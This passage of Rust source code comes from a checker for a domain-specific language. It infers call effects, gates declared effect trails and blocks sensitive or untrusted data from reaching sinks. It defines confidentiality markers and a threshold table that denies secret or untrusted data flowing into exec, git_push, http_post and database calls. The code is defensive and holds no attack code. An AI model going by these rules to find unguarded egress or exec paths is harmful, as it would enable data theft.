                    check_forecast_stmts(body, &mut violations);
                }
            }
            Declaration::Flow(f) => check_forecast_expr(&f.source, &mut violations),
            _ => {}
        }
    }
    violations
}

fn verify_forecast_call(name: &str, args: &[Expr], span: &Span, out: &mut Vec<ForecastViolation>) {
    let push = |out: &mut Vec<ForecastViolation>, kind, message: String| {
        out.push(ForecastViolation {
            kind,
            message,
            span: span.clone(),
        });
    };
    if name == "series_make" {
        // The struct form's `label` field: verified only when BOTH the
        // struct literal and the field value are literal.
        if let Some(Expr::StructLit { fields, .. }) = args.first() {
            if let Some(Expr::StringLit { value, .. }) = fields.get("label") {
                if let Err(e) = parse_label_ann(value) {
                    push(
                        out,
                        ForecastViolationKind::LabelInvalid,
                        format!(
                            "series_make: invalid label '{}' — the label must be a №322 lattice annotation ({})",
                            value, e
                        ),
                    );
                }
            }
        }
    }
    if name == "forecast_next" {
        // The literal horizon: whole number in 1..=1024 (the runtime
        // guard mirrored at check time).
        if let Some(Expr::FloatLit { value, .. }) = args.get(1) {
            if !value.is_finite()
                || value.fract() != 0.0
                || *value < 1.0
                || *value > crate::forecast::MAX_HORIZON
            {
                push(
                    out,
                    ForecastViolationKind::HorizonInvalid,
                    format!(
                        "forecast_next: horizon {} is outside the loud guard (a whole number in 1..={})",
                        value, crate::forecast::MAX_HORIZON as i64
                    ),
                );
            }
        }
    }
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn check_forecast_stmts(stmts: &[Statement], out: &mut Vec<ForecastViolation>) {
    for st in stmts {
        match st {
            Statement::LetBinding { value, .. } | Statement::Assign { value, .. } => {
                check_forecast_expr(value, out)
            }
            Statement::ExprStmt { expr, .. } | Statement::Return { value: expr, .. } => {
                check_forecast_expr(expr, out)
            }
            Statement::Each { iterable, body, .. }
            | Statement::EachWithIndex { iterable, body, .. } => {
                check_forecast_expr(iterable, out);
                check_forecast_stmts(body, out);
            }
            Statement::While {
                condition, body, ..
            } => {
                check_forecast_expr(condition, out);
                check_forecast_stmts(body, out);
            }
            Statement::IfElseBlock {
                condition,
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                check_forecast_expr(condition, out);
                check_forecast_stmts(then_body, out);
                for (c, b) in else_ifs {
                    check_forecast_expr(c, out);
                    check_forecast_stmts(b, out);
                }
                if let Some(eb) = else_body {
                    check_forecast_stmts(eb, out);
                }
            }
            Statement::IfThen {
                condition, body, ..
            } => {
                check_forecast_expr(condition, out);
                check_forecast_stmts(body, out);
            }
            Statement::Match {
                scrutinee,
                arms,
                else_body,
                ..
            } => {
                check_forecast_expr(scrutinee, out);
                for arm in arms {
                    check_forecast_stmts(arm.body(), out);
                }
                if let Some(eb) = else_body {
                    check_forecast_stmts(eb, out);
                }
            }
            _ => {}
        }
    }
}

fn check_forecast_expr(expr: &Expr, out: &mut Vec<ForecastViolation>) {
    match expr {
        Expr::FnCall { name, args, span } => {
            verify_forecast_call(name, args, span, out);
            for a in args {
                check_forecast_expr(a, out);
            }
        }
        Expr::QualifiedCall { args, .. } => {
            for a in args {
                check_forecast_expr(a, out);
            }
        }
        Expr::BinaryOp { left, right, .. } => {
            check_forecast_expr(left, out);
            check_forecast_expr(right, out);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            check_forecast_expr(condition, out);
            check_forecast_expr(then_branch, out);
            check_forecast_expr(else_branch, out);
        }
        Expr::List { items, .. } => {
            for i in items {
                check_forecast_expr(i, out);
            }
        }
        Expr::FieldAccess { object, .. } => check_forecast_expr(object, out),
        Expr::IndexAccess { object, index, .. } => {
            check_forecast_expr(object, out);
            check_forecast_expr(index, out);
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                check_forecast_expr(v, out);
            }
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            check_forecast_expr(condition, out);
            check_forecast_stmts(then_body, out);
            for (c, body) in else_ifs {
                check_forecast_expr(c, out);
                check_forecast_stmts(body, out);
            }
            if let Some(eb) = else_body {
                check_forecast_stmts(eb, out);
            }
        }
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            check_forecast_expr(scrutinee, out);
            for arm in arms {
                check_forecast_stmts(arm.body(), out);
            }
            if let Some(eb) = else_body {
                check_forecast_stmts(eb, out);
            }
        }
        Expr::Try { expr, .. } => check_forecast_expr(expr, out),
        Expr::ProvBind { inner, .. } => check_forecast_expr(inner, out),
        Expr::HandleSource { .. }
        | Expr::StringLit { .. }
        | Expr::FloatLit { .. }
        | Expr::BoolLit { .. }
        | Expr::Ident { .. } => {}
    }
}

/// Effects of a builtin call site, read from the №316 SSOT map:
/// `Source` crosses the boundary inwards → `io`; `Sink` crosses
/// outwards → `io`, plus `audit` when the external effect is not
/// undoable-pure (a persistent, auditable write: state/db/file/memory
/// writes, delivery). `Pure`/`Lift` call sites carry no effect.
fn builtin_effects(name: &str) -> EffectSet {
    let mut set = EffectSet::new();
    // ── №352 (ADR-0174 §3.1): the directed audio effects ride the same
    //    trail gate — the direction table is the SSOT (beside the №332
    //    media-producing table). A call in an undeclared direction is a
    //    compile error (factual ⊑ declared).
    match audio_direction(name) {
        AudioDirection::Listen => {
            set.insert(Effect::Listen);
        }
        AudioDirection::Speak => {
            set.insert(Effect::Speak);
        }
        AudioDirection::Both => {
            set.insert(Effect::Listen);
            set.insert(Effect::Speak);
        }
        AudioDirection::None => {}
    }
    if let Some(class) = classify(name) {
        match class.role {
            Role::Source => {
                set.insert(Effect::Io);
            }
            Role::Sink => {
                set.insert(Effect::Io);
                if class.reversibility != Reversibility::Pure {
                    set.insert(Effect::Audit);
                }
            }
            Role::Pure | Role::Lift => {}
        }
    }
    set
}

// ── №352 (ADR-0174 §3.1): the directed-audio SSOT table ─────────────

/// The audio direction of a builtin (the naryad's two directed effects
/// over Audio). Channel-state builtins (`duplex_open`/`duplex_state`)
/// are direction-NEUTRAL: opening a channel and reading its state are
/// not flows of audio.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum AudioDirection {
    None,
    Listen,
    Speak,
    Both,
}

fn audio_direction(name: &str) -> AudioDirection {
    match name {
        // listen (audio in): STT-class surfaces + the listen stream.
        "stt_transcribe" | "whisper_transcribe" | "voice_enroll" | "listen_start"
        | "listen_stop" => AudioDirection::Listen,
        // speak (audio out): TTS-class surfaces + the speak stream.
        "tts_generate" | "tts_send" | "tts_speak" | "speak_start" | "speak_stop" => {
            AudioDirection::Speak
        }
        // The omni surface is both directions in one call (№334).
        "omni_ask" => AudioDirection::Both,
        _ => AudioDirection::None,
    }
}

/// Walk one expression collecting effect-bearing call sites.
/// `contract_of` resolves a call name (pattern, `tool.method`, or a
/// builtin) to its effect contract.
fn walk_effects_expr(expr: &Expr, contract_of: &dyn Fn(&str) -> EffectSet, acc: &mut EffectSet) {
    match expr {
        // №332 (ADR-0164): HandleSource carries the source-capture effect
        // (store insert — io by the №316 SSOT); ProvBind delegates to the
        // inner construction.
        Expr::HandleSource { .. } => acc.extend(builtin_effects("media_source_capture")),
        Expr::ProvBind { inner, .. } => walk_effects_expr(inner, contract_of, acc),
        Expr::FnCall { name, args, .. } => {
            acc.extend(contract_of(name));
            for a in args {
                walk_effects_expr(a, contract_of, acc);
            }
        }
        Expr::QualifiedCall {
            module,
            function,
            args,
            ..
        } => {
            let qualified = format!("{module}.{function}");
            acc.extend(contract_of(&qualified));
            for a in args {
                walk_effects_expr(a, contract_of, acc);
            }
        }
        Expr::BinaryOp { left, right, .. } => {
            walk_effects_expr(left, contract_of, acc);
            walk_effects_expr(right, contract_of, acc);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            walk_effects_expr(condition, contract_of, acc);
            walk_effects_expr(then_branch, contract_of, acc);
            walk_effects_expr(else_branch, contract_of, acc);
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            walk_effects_expr(condition, contract_of, acc);
            walk_effects_stmts(then_body, contract_of, acc);
            for (_, body) in else_ifs {
                walk_effects_stmts(body, contract_of, acc);
            }
            if let Some(eb) = else_body {
                walk_effects_stmts(eb, contract_of, acc);
            }
        }
        // №369: match-as-expression — scrutinee + arm bodies + else.
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            walk_effects_expr(scrutinee, contract_of, acc);
            for arm in arms {
                walk_effects_stmts(arm.body(), contract_of, acc);
            }
            if let Some(eb) = else_body {
                walk_effects_stmts(eb, contract_of, acc);
            }
        }
        Expr::Try { expr, .. } => walk_effects_expr(expr, contract_of, acc),
        Expr::List { items, .. } => {
            for i in items {
                walk_effects_expr(i, contract_of, acc);
            }
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                walk_effects_expr(v, contract_of, acc);
            }
        }
        Expr::IndexAccess { object, index, .. } => {
            walk_effects_expr(object, contract_of, acc);
            walk_effects_expr(index, contract_of, acc);
        }
        Expr::FieldAccess { object, .. } => walk_effects_expr(object, contract_of, acc),
        Expr::StringLit { .. } | Expr::FloatLit { .. } | Expr::BoolLit { .. } => {}
        Expr::Ident { .. } => {}
    }
}

/// Walk one statement list collecting effects (recurses into nested
/// blocks; memory side-effect statements are `audit` effects).
fn walk_effects_stmts(
    stmts: &[Statement],
    contract_of: &dyn Fn(&str) -> EffectSet,
    acc: &mut EffectSet,
) {
    for stmt in stmts {
        match stmt {
            Statement::LetBinding { value, .. } | Statement::Assign { value, .. } => {
                walk_effects_expr(value, contract_of, acc);
            }
            Statement::Each { iterable, body, .. }
            | Statement::EachWithIndex { iterable, body, .. } => {
                walk_effects_expr(iterable, contract_of, acc);
                walk_effects_stmts(body, contract_of, acc);
            }
            Statement::While {
                condition, body, ..
            } => {
                walk_effects_expr(condition, contract_of, acc);
                walk_effects_stmts(body, contract_of, acc);
            }
            Statement::IfElseBlock {
                condition,
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                walk_effects_expr(condition, contract_of, acc);
                walk_effects_stmts(then_body, contract_of, acc);
                for (_, body) in else_ifs {
                    walk_effects_stmts(body, contract_of, acc);
                }
                if let Some(eb) = else_body {
                    walk_effects_stmts(eb, contract_of, acc);
                }
            }
            Statement::IfThen {
                condition, body, ..
            } => {
                walk_effects_expr(condition, contract_of, acc);
                walk_effects_stmts(body, contract_of, acc);
            }
            Statement::Return { value, .. } | Statement::ExprStmt { expr: value, .. } => {
                walk_effects_expr(value, contract_of, acc);
            }
            Statement::Match {
                scrutinee,
                arms,
                else_body,
                ..
            } => {
                walk_effects_expr(scrutinee, contract_of, acc);
                for arm in arms {
                    let body = match arm {
                        MatchArm::Exact(_, b)
                        | MatchArm::StartsWith(_, b)
                        | MatchArm::Contains(_, b)
                        | MatchArm::Compare(_, _, b) => b,
                    };
                    walk_effects_stmts(body, contract_of, acc);
                }
                if let Some(eb) = else_body {
                    walk_effects_stmts(eb, contract_of, acc);
                }
            }
            Statement::Memorize(m) => {
                // Persistent memory write — an audit effect (ADR-0154 §9).
                acc.insert(Effect::Io);
                acc.insert(Effect::Audit);
                walk_effects_expr(&m.value, contract_of, acc);
            }
            Statement::Forget(f) => {
                acc.insert(Effect::Io);
                acc.insert(Effect::Audit);
                walk_effects_expr(&f.query, contract_of, acc);
            }
            Statement::Relate(r) => {
                acc.insert(Effect::Io);
                acc.insert(Effect::Audit);
                walk_effects_expr(&r.from, contract_of, acc);
                walk_effects_expr(&r.to, contract_of, acc);
            }
            Statement::Break | Statement::Continue => {}
        }
    }
}

/// One effect-trail container: a name key resolvable at call sites
/// (`"P"`, `"tool.method"`, `"LP"`), its optional declared trail, and
/// the body kind (learnables have no statement body — their factual
/// effect is fixed `{io}`: a model call).
struct EffectContainer<'a> {
    key: String,
    declared: Option<&'a EffectAnn>,
    name_for_errors: String,
    kind: ContainerKind<'a>,
}

enum ContainerKind<'a> {
    Statements(&'a [Statement]),
    Learnable,
}

/// Compute the whole-program effect trail: fixpoint over the pattern
/// call graph, then gate every DECLARED trail against the inferred
/// effects (factual ⊑ declared; excess = compile error with the list).
///
/// Recursion (ADR-0154 §9 decision): the effect domain is the
/// 4-element powerset of `{io, audit}` — union-joins over this finite
/// flat lattice converge in ≤ 4 passes, so the inference CONVERGES on
/// recursive patterns without annotations (the dispatcher's No-Go
/// signal does not fire; an explicit trail on recursive patterns is
/// welcome but not required). An unannotated recursive pattern
/// therefore behaves predictably: its effects are inferred, and the
/// gate applies only where a trail is declared.
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn check_effect_trails(declarations: &[Declaration], errors: &mut Vec<SpannedError>) {
    // ── Validate every declared trail (bad words are loud) and collect
    //    containers; a trail that failed validation is NOT registered
    //    in `declared`, so the gate skips it — the word error is the
    //    one the user sees.
    let mut containers: Vec<EffectContainer> = Vec::new();
    let mut declared: HashMap<String, EffectSet> = HashMap::new();

    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => {
                if let Some(ann) = &p.effects {
                    validate_effect_ann(ann, &format!("pattern '{}'", p.name), errors);
                }
            }
            Declaration::LearnablePattern(lp) => {
                if let Some(ann) = &lp.effects {
                    validate_effect_ann(ann, &format!("learnable pattern '{}'", lp.name), errors);
                }
            }
            Declaration::Tool(t) => {
                for m in &t.methods {
                    if let Some(ann) = &m.effects {
                        validate_effect_ann(
                            ann,
                            &format!("tool method '{}.{}'", t.name, m.name),
                            errors,
                        );
                    }
                }
            }
            _ => {}
        }
    }

    #[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
    fn register<'a>(
        containers: &mut Vec<EffectContainer<'a>>,
        declared: &mut HashMap<String, EffectSet>,
        key: String,
        name_for_errors: String,
        ann: Option<&'a EffectAnn>,
        kind: ContainerKind<'a>,
    ) {
        if let Some(ann) = ann {
            if let Ok(set) = parse_effect_set(ann) {
                declared.insert(key.clone(), set);
            }
        }
        containers.push(EffectContainer {
            key,
            declared: ann,
            name_for_errors,
            kind,
        });
    }

    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => register(
                &mut containers,
                &mut declared,
                p.name.clone(),
                format!("pattern '{}'", p.name),
                p.effects.as_ref(),
                ContainerKind::Statements(&p.body),
            ),
            Declaration::LearnablePattern(lp) => register(
                &mut containers,
                &mut declared,
                lp.name.clone(),
                format!("learnable pattern '{}'", lp.name),
                lp.effects.as_ref(),
                ContainerKind::Learnable,
            ),
            Declaration::Tool(t) => {
                for m in &t.methods {
                    register(
                        &mut containers,
                        &mut declared,
                        format!("{}.{}", t.name, m.name),
                        format!("tool method '{}.{}'", t.name, m.name),
                        m.effects.as_ref(),
                        ContainerKind::Statements(&m.body),
                    );
                }
            }
            _ => {}
        }
    }

    // A DECLARED trail is the call's contract (interface semantics);
    // otherwise the current fixpoint estimate; builtins via the №316
    // SSOT; unknown names carry no effects.
    let contract_of = |name: &str,
                       inferred: &HashMap<String, EffectSet>,
                       declared: &HashMap<String, EffectSet>|
     -> EffectSet {
        if let Some(d) = declared.get(name) {
            return d.clone();
        }
        if let Some(e) = inferred.get(name) {
            return e.clone();
        }
        builtin_effects(name)
    };

    let factual_effects = |kind: &ContainerKind,
                           inferred: &HashMap<String, EffectSet>,
                           declared: &HashMap<String, EffectSet>|
     -> EffectSet {
        match kind {
            ContainerKind::Learnable => {
                // A learnable pattern IS an LLM call — io by
                // construction (№316: call_llm is a Source).
                let mut s = EffectSet::new();
                s.insert(Effect::Io);
                s
            }
            ContainerKind::Statements(body) => {
                let mut acc = EffectSet::new();
                let resolve = |name: &str| contract_of(name, inferred, declared);
                walk_effects_stmts(body, &resolve, &mut acc);
                acc
            }
        }
    };

    // ── Fixpoint over the (possibly recursive) call graph ──
    let mut inferred: HashMap<String, EffectSet> = containers
        .iter()
        .map(|c| (c.key.clone(), EffectSet::new()))
        .collect();
    let max_passes = (containers.len() + 2).clamp(4, 16);
    for _ in 0..max_passes {
        let mut changed = false;
        for c in &containers {
            let new_set = factual_effects(&c.kind, &inferred, &declared);
            if inferred.get(&c.key) != Some(&new_set) {
                inferred.insert(c.key.clone(), new_set);
                changed = true;
            }
        }
        if !changed {
            break;
        }
    }

    // ── Gate every DECLARED trail: factual ⊑ declared ──
    for c in &containers {
        let Some(ann) = c.declared else { continue };
        let Some(declared_set) = declared.get(&c.key) else {
            continue;
        };
        let actual = factual_effects(&c.kind, &inferred, &declared);
        let excess: Vec<Effect> = actual.difference(declared_set).copied().collect();
        if excess.is_empty() {
            continue;
        }
        let fmt = |es: &[Effect]| {
            let words: Vec<&str> = es.iter().map(|e| e.word()).collect();
            if words.is_empty() {
                "⟨⟩".to_string()
            } else {
                format!("⟨{}⟩", words.join(", "))
            }
        };
        let declared_sorted: Vec<Effect> = declared_set.iter().copied().collect();
        let actual_sorted: Vec<Effect> = actual.iter().copied().collect();
        errors.push(SpannedError::at(
            format!(
                "effect trail violation on {}: declared {} but body requires {} (excess: {})",
                c.name_for_errors,
                fmt(&declared_sorted),
                fmt(&actual_sorted),
                excess
                    .iter()
                    .map(|e| e.word())
                    .collect::<Vec<_>>()
                    .join(", "),
            ),
            ann.span.clone(),
        ));
    }
}

// ── Sink clearance (Наряд №325, ADR-0161) ────────────────────────────

/// One sink call-site whose argument label does not clear the sink.
#[derive(Debug, Clone)]
pub struct SinkViolation {
    /// Container tag: `pattern P`, `tool t.m`, `route GET /x`, ...
    pub container: String,
    /// Sink builtin name (from the №316 classification — never a
    /// hand-written list).
    pub fn_name: String,
    /// 0-based index of the offending argument.
    pub arg_index: usize,
    pub span: Span,
    /// The argument's inferred label (№322/№323 machinery).
    pub label: Label,
    /// Which bridge threshold failed (№391): the clearance reason —
    /// e.g. "untrusted-exec", "secret-exec", "untrusted-egress",
    /// "private-egress", "private-db", "irreversible-content". Consumed
    /// by the deny message (explainable refusal) and by №392 DenyEvent.
    pub reason: &'static str,
    /// №967 (gh#1954, ADR-0154 §13.8 п.2): the declared annotation raw on
    /// the flow output terminator — the §12.2 claim whose mismatch is
    /// refused (`output-claim-mismatch`). None at every other site.
    pub annotation: Option<String>,
}

/// Conservative confidentiality markers for string LITERALS (ADR-0161
/// §3): a literal carrying a personal-data marker (passport / SNILS /
/// diagnosis / confidential wording — the vocabulary is deliberately
/// small and bilingual-safe) or a private-infrastructure URL marker is
/// treated as `private, trusted`. Sound: markers are conservative —
/// a literal without markers stays bottom, an unannotated program
/// keeps passing unless it actually carries the marked data to a sink.
fn literal_confidentiality(text: &str) -> bool {
    let lower = text.to_lowercase();
    const WORD_MARKERS: &[&str] = &[
        "паспорт",
        "снилс",
        "диагноз",
        "конфиденциальн",
        "персональн",
        "секретн",
        "confidential",
        "passport",
        "social security",
    ];
    if WORD_MARKERS.iter().any(|m| lower.contains(m)) {
        return true;
    }
    // Private-infrastructure URL markers (ADR-0161 §3): a literal
    // address/host pointing at internal infrastructure names private
    // data — the destination IS the leak vector.
    const URL_MARKERS: &[&str] = &["internal", "intranet", "corp.", "private", "secret"];
    if URL_MARKERS.iter().any(|m| lower.contains(m)) {
        return true;
    }
    // Structural markers: passport RU (dddd dddddd / dddddddd), SNILS
    // (ddd-ddd-ddd d), card-like 16-digit groups are covered by the
    // word markers above in the corpus; the digit shapes below catch
    // the bare-number forms.
    let digits: Vec<char> = lower.chars().collect();
    let digit_at = |i: usize| digits.get(i).is_some_and(|c| c.is_ascii_digit());
    let pasp = (0..digits.len()).filter(|i| digit_at(*i)).any(|i| {
        // 4 digits, optional space/dash, 6 digits
        (0..4).all(|k| digit_at(i + k))
            && matches!(digits.get(i + 4), None | Some(' ') | Some('-'))
            && (0..6).all(|k| digit_at(i + 5 + k))
            && digits.get(i + 11).is_none_or(|c| !c.is_ascii_digit())
    });
    if pasp {
        return true;
    }
    let snils = (0..digits.len()).filter(|i| digit_at(*i)).any(|i| {
        (0..3).all(|k| digit_at(i + k))
            && digits.get(i + 3) == Some(&'-')
            && (0..3).all(|k| digit_at(i + 4 + k))
            && digits.get(i + 7) == Some(&'-')
            && (0..3).all(|k| digit_at(i + 8 + k))
            && digits.get(i + 11).is_none_or(|c| !c.is_ascii_digit())
    });
    snils
}

/// The seed label of a global entity initializer: a literal carrying
/// confidentiality markers is `private, trusted`; everything else is
/// bottom (the №322 permissive default).
fn entity_seed_label(value: Option<&Expr>) -> Label {
    match value {
        Some(Expr::StringLit { value, .. }) if literal_confidentiality(value) => Label {
            user: Default::default(),
            conf: crate::labels::Conf::Private,
            integrity: crate::labels::Integrity::Trusted,
            consent: Default::default(),
        },
        _ => Label::bottom(),
    }
}

/// Label of an expression, extending the №323 expression rules with the
/// literal confidentiality markers (ADR-0161 §3) and the №332 perception
/// forms: `source <origin>` carries the origin's declared label; `from
/// <origin> <construction>` carries the JOIN of the origin label and the
/// construction's data-flow label (conservative — the strongest axis wins).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn sink_arg_label(
    expr: &Expr,
    env: &BTreeMap<String, Label>,
    origin_labels: &BTreeMap<String, Label>,
) -> Label {
    match expr {
        Expr::StringLit { value, .. } if literal_confidentiality(value) => Label {
            user: Default::default(),
            conf: crate::labels::Conf::Private,
            integrity: crate::labels::Integrity::Trusted,
            consent: Default::default(),
        },
        Expr::HandleSource { origin, .. } => origin_labels
            .get(origin)
            .cloned()
            .unwrap_or_else(Label::bottom),
        Expr::ProvBind { origin, inner, .. } => {
            let o = origin_labels
                .get(origin)
                .cloned()
                .unwrap_or_else(Label::bottom);
            o.join(&expr_label(inner, env))
        }
        _ => expr_label(expr, env),
    }
}

type SinkCheck<'a> =
    &'a dyn Fn(&Expr, &str, &BTreeMap<String, Label>, &FlowCtx, &mut Vec<SinkViolation>);

/// Flow context for the №325 walk (Naryad #387): the var → origin-kind
/// alias map (so `let g = f; let h = g;` keeps the media provenance —
/// the alias-invariance contract), the origin name → kind vocabulary
/// (a clone — nested fns cannot capture the outer local), and the
/// likeness-token presence flag (a bound `likeness_verify` result
/// lexically before the gated call). Conservative by construction:
/// branch/loop-bound tokens and aliases do NOT escape their fork
/// (fail-closed — the entry state survives).
#[derive(Default, Clone)]
struct FlowCtx {
    /// var name -> origin kind ("camera" | "likeness" | ...).
    origin_kinds: BTreeMap<String, String>,
    /// origin name -> kind (the declared vocabulary, read-only).
    origin_kind_map: BTreeMap<String, String>,
    /// a `likeness_verify` result is bound in the current body scope.
    token_bound: bool,
    /// №349: `profile duty { materialization: denied }` resolved — the
    /// text-materialization of private-labeled values is a compile error.
    duty_materialization_denied: bool,
    /// №349: `profile duty { surfaces: local_only }` resolved — network
    /// sinks (the №316 Network label class) are compile errors.
    duty_surfaces_local_only: bool,
    /// №729: var name → the read-back domain the value carries ("cron" |
    /// "mtree") — populated from the paired Sources (direct call,
    /// let-chain, field read, `to_string`), dropped on any foreign
    /// binding (fail-closed, the №387 alias posture).
    readback_domains: BTreeMap<String, String>,
}

/// Resolve the origin kind a media argument carries: a direct
/// `source <origin>` handle, or a variable bound through the alias
/// chain (the №387 FlowCtx). Unknown provenance -> None.
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn media_arg_origin_kind(expr: &Expr, ctx: &FlowCtx) -> Option<String> {
    match expr {
        Expr::HandleSource { origin, .. } => ctx.origin_kind_map.get(origin).cloned(),
        // №387: the ProvBind construction (`from <origin> media_store_*`)
        // carries the same provenance as a direct capture.
        Expr::ProvBind { origin, .. } => ctx.origin_kind_map.get(origin).cloned(),
        Expr::Ident { name, .. } => ctx.origin_kinds.get(name).cloned(),
        _ => None,
    }
}

/// №729: resolve the read-back domain an expression carries — a var
/// bound (directly or through a let-chain / field read / `to_string`)
/// from a paired Source. ANY other shape is foreign admixture -> None
/// (fail-closed — the conservative boundary of the pair table).
/// №532: the non-carrying tail is EXPLICIT — a new Expr variant is a
/// compile error here until it is consciously classified (the
/// read-back domain never rides a new shape by default).
fn readback_domain(expr: &Expr, ctx: &FlowCtx) -> Option<String> {
    match expr {
        Expr::Ident { name, .. } => ctx.readback_domains.get(name).cloned(),
        Expr::FieldAccess { object, .. } => readback_domain(object, ctx),
        Expr::FnCall { name, args, .. } if name == "to_string" && args.len() == 1 => {
            readback_domain(&args[0], ctx)
        }
        Expr::StringLit { .. }
        | Expr::FloatLit { .. }
        | Expr::BoolLit { .. }
        | Expr::FnCall { .. }
        | Expr::QualifiedCall { .. }
        | Expr::BinaryOp { .. }
        | Expr::IfElse { .. }
        | Expr::List { .. }
        | Expr::IndexAccess { .. }
        | Expr::StructLit { .. }
        | Expr::BlockIfElse { .. }
        | Expr::MatchExpr { .. }
        | Expr::Try { .. }
        | Expr::HandleSource { .. }
        | Expr::ProvBind { .. } => None,
    }
}

/// №729: does the paired Source feed this sink's lookup-key position?
/// The exemption exists only for the pair table's (sink, key_arg) rows
/// AND only when the argument's provenance is the pair's own domain.
fn readback_pair_clears(fn_name: &str, arg_index: usize, arg: &Expr, ctx: &FlowCtx) -> bool {
    let domain = match readback_domain(arg, ctx) {
        Some(d) => d,
        None => return false,
    };
    READBACK_PAIRS
        .iter()
        .any(|p| p.sink == fn_name && p.key_arg == arg_index && p.domain == domain)
}

/// Collect sink call-sites whose argument labels do not clear the sink
/// (№325, ADR-0161 §2). The sink list comes from the №316 SSOT map
/// (`Role::Sink`) — never a hand-written list. Confidentiality
/// clearance: a sink requires `public` (and `poisoned` clears nothing).
/// The EXEC class additionally refuses untrusted data (an integrity
/// decision gate for command execution; the general integrity gate is
/// №327). The VOICE class additionally refuses anything without a
/// consent scope (consent SOURCES are Phase 2, №335 — until then every
/// voice egress is unconsented by default, loud by design).
/// ── Naryad #391: the data ↔ action bridge — per-sink thresholds ──────
///
/// The bridge rule for ACTION sinks: the decision argument (command /
/// URL / SQL / addressee) must satisfy BOTH axes of the label lattice
/// (ADR-0154):
///   - confidentiality: label.conf ⊑ Public (the action must not leak
///     secrets into its own trace);
///   - integrity: label.integrity ≥ Trusted (untrusted data must not
///     drive an irreversible action).
///
/// This is the SYSTEMATIC rule the point classes (UNTRUSTED_EXEC_DECISION,
/// SECRET_TO_EXEC, SECRET_EGRESS_VCS, SECRET_EGRESS_NETWORK, PII_EGRESS_*)
/// were hand-expressing; the classes stay (leak-suite vocabulary, DoD в —
/// nothing is weakened), the table documents the thresholds per sink.
///
/// Orthogonality with grants (№390): the grant check authorizes the
/// ACTION (scope/TTL/quota, runtime); the bridge gates the DATA that
/// feeds it (labels, compile time). `db_execute_with_grant` is not a
/// №325 sink — its grant gates are runtime-only; the bridge does not
/// duplicate them.
pub struct ActionBridgeThreshold {
    pub sink: &'static str,
    /// Human-readable decision-argument description.
    pub decision_arg: &'static str,
    /// The confidentiality threshold (always Public today — the action
    /// trace must not carry secrets).
    pub max_conf: &'static str,
    /// The integrity threshold (always Trusted today — untrusted data
    /// must not drive the action).
    pub min_integrity: &'static str,
    /// How the integrity half is enforced for this sink.
    pub integrity_enforcement: &'static str,
}

pub const ACTION_BRIDGE: &[ActionBridgeThreshold] = &[
    ActionBridgeThreshold {
        sink: "exec",
        decision_arg: "arg 0 — command",
        max_conf: "public",
        min_integrity: "trusted",
        integrity_enforcement: "clearance (UNTRUSTED_EXEC_DECISION)",
    },
    ActionBridgeThreshold {
        sink: "exec_argv",
        decision_arg: "arg 0 — binary",
        max_conf: "public",
        min_integrity: "trusted",
        integrity_enforcement: "clearance (UNTRUSTED_EXEC_DECISION)",
    },
    ActionBridgeThreshold {
        sink: "git_push",
        decision_arg: "arg 0 — remote URL/ref",
        max_conf: "public",
        min_integrity: "trusted",
        integrity_enforcement: "clearance (UNTRUSTED_EGRESS_NETWORK; №391 adds the integrity half)",
    },
    ActionBridgeThreshold {
        sink: "http_post",
        decision_arg: "arg 0 — URL",
        max_conf: "public",
        min_integrity: "trusted",
        integrity_enforcement: "clearance (UNTRUSTED_EGRESS_NETWORK; body args = egress classes)",
    },
    ActionBridgeThreshold {
        sink: "send_message",
        decision_arg: "arg 0 — chat/addressee",
        max_conf: "public",
        min_integrity: "trusted",
        integrity_enforcement: "clearance (UNTRUSTED_EGRESS_NETWORK; body args = egress classes)",
    },
    ActionBridgeThreshold {
        sink: "db_execute",
        decision_arg: "arg 0 — SQL",
        max_conf: "public",
        min_integrity: "trusted",
        integrity_enforcement: "clearance for confidentiality (private-db); integrity via SQL_DYNAMIC (non-literal SQL is refused before the bridge can see it)",
    },
];

/// ── Naryad #729 (gh#1350 Ask 2, the owner verbatim (a)) ──────────────
/// The sanctioned read-back pairs: a value originating from the paired
/// Source of the SAME domain, used as the destructive lookup key of the
/// paired Sink, clears the sink gate for that key position. The
/// mechanism fact (the #1350 package §2): the paired sinks are
/// MATCH-ONLY — the key never persists new data into the state
/// (`cron_remove` filters stored entries by the key, `builtins/cron.rs`;
/// `mtree_forget` removes the node the key addresses,
/// `builtins/memory.rs`) — the data returns to the domain it came from;
/// no egress channel by construction. The mtree twin is `mtree_forget`,
/// NOT `mtree_store`: store's arg 0 is the PAYLOAD text (auto-assigned
/// id, admission-scored — `memory.rs:478`) with NO key position, so a
/// store call stays gated in full (the #1350 issue's «mtree reads →
/// mtree_store» conjecture is corrected by the source).
///
/// The conservative boundary (fail-closed, №523/№531): the provenance
/// chain must be paired-source-only — field reads and `to_string`
/// preserve the domain, ANY foreign admixture (concat/interpolation
/// with data not originating from the paired Source) loses the
/// exemption; the key POSITION only (multi-arg sinks keep every other
/// position gated — the TAINT_PERSISTENCE vocabulary); a poisoned label
